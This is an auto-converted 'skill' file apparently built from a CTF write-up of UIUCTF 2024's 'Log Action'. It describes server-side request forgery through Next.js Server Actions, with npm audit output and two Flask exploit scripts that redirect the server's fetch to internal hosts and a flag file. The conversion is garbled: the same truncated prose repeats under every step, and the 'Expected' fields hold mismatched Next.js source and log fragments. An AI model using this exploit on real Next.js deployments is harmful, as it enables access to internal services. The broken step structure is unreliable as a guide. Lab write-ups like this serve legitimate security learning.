---
id: challenge-log-action-7f4dc9
name: Log Action
description: Solved by: @siunam 105 solves / 431 points Author: @Minh Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [log action, ssrf, uiuctf 2024, log, action]
tools: [python, file, docker]
artifacts: [.zip, .txt, .yml, .json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-85e415d1b2b8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Log Action

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-85e415d1b2b8.json` (`TECH-3D973DEB44340459`)
**Source validation:** `imported`

## When to use

- Log Action
- ssrf
- UIUCTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can see that it has login page. We can try to login as a random user just for testing purpose: According to the challenge's description, this login page appears to be broken. There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing the source, we can have the following findings! The application separates the front-end and the back-end The front-end uses Next.js and Tailwind CSS, the back-

```bash
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|12:29:43(HKT)]
└> file log-action.zip
log-action.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|12:29:45(HKT)]
└> unzip log-action.zip
Archive:  log-action.zip
   creating: log-action/
   creating: log-action/backend/
  inflating: log-action/backend/flag.txt
  inflating: log-action/docker-compose.yml
   creating: log-action/frontend/
  inflating: log-action/frontend/.gitignore
  inflating: log-action/frontend/Dockerfile
  inflating: log-action/frontend/entrypoint.sh
  inflating: log-action/frontend/next-env.d.ts
  inflating: log-action/frontend/next.config.mjs
  inflating: log-action/frontend/package-lock.json
  inflating: log-action/frontend/package.json
  inflating: log-action/frontend/postcss.config.mjs
   creating: log-action/frontend/src/
   creating: log-action/frontend/src/app/
   creating: log-action/frontend/src/app/admin/
  inflating: log-action/frontend/src/app/admin/page.tsx
  inflating: log-action/frontend/src/app/global.css
  inflating: log-action/frontend/src/app/layout.tsx
   creating: log-action/frontend/src/app/login/
  inflating: log-action/frontend/src/app/login/page.tsx
   creating: log-action/frontend/src/app/logout/
  inflating: log-action/frontend/src/app/logout/page.tsx
  inflating: log-action/frontend/src/app/page.tsx
  inflating: log-action/frontend/src/auth.config.ts
  inflating: log-action/frontend/src/auth.ts
   creating: log-action/frontend/src/lib/
  inflating: log-action/frontend/src/lib/actions.ts
  inflating: log-action/frontend/src/middleware.ts
  inflating: log-action/frontend/tailwind.config.ts
  inflating: log-action/frontend/tsconfig.json
```

**Expected:** async function createRedirectRenderResult( req: BaseNextRequest, res: BaseNextResponse, originalHost: Host, redirectUrl: string, basePath: string, staticGenerationStore: StaticGenerationStore ) { res.setHeader('x-action-redirect', redirectUrl) [...] // If we're redirecting to another route of this Next.js application, we'll // try to stream the response from the other worker path. When that works, // we can save an extra roundtrip and avoid a full page reload. // When the redirect URL starts wit

### 2. Enumeration (command 2)

Index page: In here, we can see that it has login page. We can try to login as a random user just for testing purpose: According to the challenge's description, this login page appears to be broken. There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing the source, we can have the following findings! The application separates the front-end and the back-end The front-end uses Next.js and Tailwind CSS, the back-

```bash
import Link from "next/link";

export default function Page() {
  return (
    
      
        Admin
      
      Very cool! You logged in as admin!
      Log out
    
  );
}
```

**Expected:** async function createRedirectRenderResult( req: BaseNextRequest, res: BaseNextResponse, originalHost: Host, redirectUrl: string, basePath: string, staticGenerationStore: StaticGenerationStore ) { res.setHeader('x-action-redirect', redirectUrl) [...] // If we're redirecting to another route of this Next.js application, we'll // try to stream the response from the other worker path. When that works, // we can save an extra roundtrip and avoid a full page reload. // When the redirect URL starts wit

### 3. Enumeration (command 3)

Index page: In here, we can see that it has login page. We can try to login as a random user just for testing purpose: According to the challenge's description, this login page appears to be broken. There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing the source, we can have the following findings! The application separates the front-end and the back-end The front-end uses Next.js and Tailwind CSS, the back-

```bash
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|12:57:30(HKT)]
└> cd log-action/frontend
┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action/log-action/frontend)-[2024.07.01|12:57:32(HKT)]
└> npm audit
# npm audit report

next  >=13.4.0 <14.1.1
Severity: high
Next.js Server-Side Request Forgery in Server Actions - https://github.com/advisories/GHSA-fr5h-rqp8-mj6g
fix available via `npm audit fix --force`
Will install next@14.2.4, which is outside the stated dependency range
node_modules/next

1 high severity vulnerability

To address all issues, run:
  npm audit fix --force
```

**Expected:** async function createRedirectRenderResult( req: BaseNextRequest, res: BaseNextResponse, originalHost: Host, redirectUrl: string, basePath: string, staticGenerationStore: StaticGenerationStore ) { res.setHeader('x-action-redirect', redirectUrl) [...] // If we're redirecting to another route of this Next.js application, we'll // try to stream the response from the other worker path. When that works, // we can save an extra roundtrip and avoid a full page reload. // When the redirect URL starts wit

### 4. Exploitation

Let's write a simple Flask app to verify that! Then send the POST request at /logout again: Nice! We can now read the response body! Wait... How can we reach the challenge's internal services? Well, redirect! In our Flask app, we can redirect the server-side's fetch to our intended resource. Let's update our Flask app source code! Nice! The SSRF worked! To get the flag, we can redirect the server-side's fetch to the internal back-end. Uhh... How can we know the back-end IP address?? Since the ch

```python
#!/usr/bin/env python3
from flask import Flask, request, Response

app = Flask(__name__)

@app.route('/login')
def exploit():
    # CORS preflight check
    if request.method == 'HEAD':
        response = Response()
        response.headers['Content-Type'] = 'text/x-component'
        return response
    # after CORS preflight check
    elif request.method == 'GET':
        return 'After CORS preflight check'

if __name__ == '__main__':
    app.run(port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)] └> python3 exploit.py [...] ... ┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)] └> python3 exploit.py [...] 127.0.0.1 - - [01/Jul/2024 15:02:34] "HEAD /login HTTP/1.1" 200 - 127.0.0.1 - - [01/Jul/2024 15:02:35] "GET /login HTTP/1.1" 200 - ... [...] elif request.method == 'GET': ssrfUrl = 'http://{target_ip}/flag.txt' return redirect(ssrfUrl) [...]

### 5. Exploitation (command 2)

Let's write a simple Flask app to verify that! Then send the POST request at /logout again: Nice! We can now read the response body! Wait... How can we reach the challenge's internal services? Well, redirect! In our Flask app, we can redirect the server-side's fetch to our intended resource. Let's update our Flask app source code! Nice! The SSRF worked! To get the flag, we can redirect the server-side's fetch to the internal back-end. Uhh... How can we know the back-end IP address?? Since the ch

```python
#!/usr/bin/env python3
from flask import Flask, request, Response, redirect

app = Flask(__name__)

@app.route('/login')
def exploit():
    # CORS preflight check
    if request.method == 'HEAD':
        response = Response()
        response.headers['Content-Type'] = 'text/x-component'
        return response
    # after CORS preflight check
    elif request.method == 'GET':
        ssrfUrl = 'http://localhost:3000/'
        return redirect(ssrfUrl)

if __name__ == '__main__':
    app.run(port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)] └> python3 exploit.py [...] ... ┌[siunam♥Mercury]-(~/ctf/UIUCTF-2024/Web/Log-Action)-[2024.07.01|14:54:52(HKT)] └> python3 exploit.py [...] 127.0.0.1 - - [01/Jul/2024 15:02:34] "HEAD /login HTTP/1.1" 200 - 127.0.0.1 - - [01/Jul/2024 15:02:35] "GET /login HTTP/1.1" 200 - ... [...] elif request.method == 'GET': ssrfUrl = 'http://{target_ip}/flag.txt' return redirect(ssrfUrl) [...]

## Placeholders to review

`UIUCTF`, `HKT`, `GHSA`, `CORS`, `HEAD`, `GET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
